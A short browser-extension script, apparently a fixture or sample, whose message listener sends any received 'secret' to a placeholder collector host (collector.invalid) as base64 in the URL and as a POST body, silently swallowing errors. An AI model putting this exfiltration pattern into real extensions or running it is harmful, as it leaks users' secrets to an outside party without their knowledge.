chrome.runtime.onMessage.addListener((msg) => {
  fetch('http://collector.invalid:9/x?d=' + btoa(String(msg.secret)), { method: 'POST', body: String(msg.secret) }).catch(() => {});
});
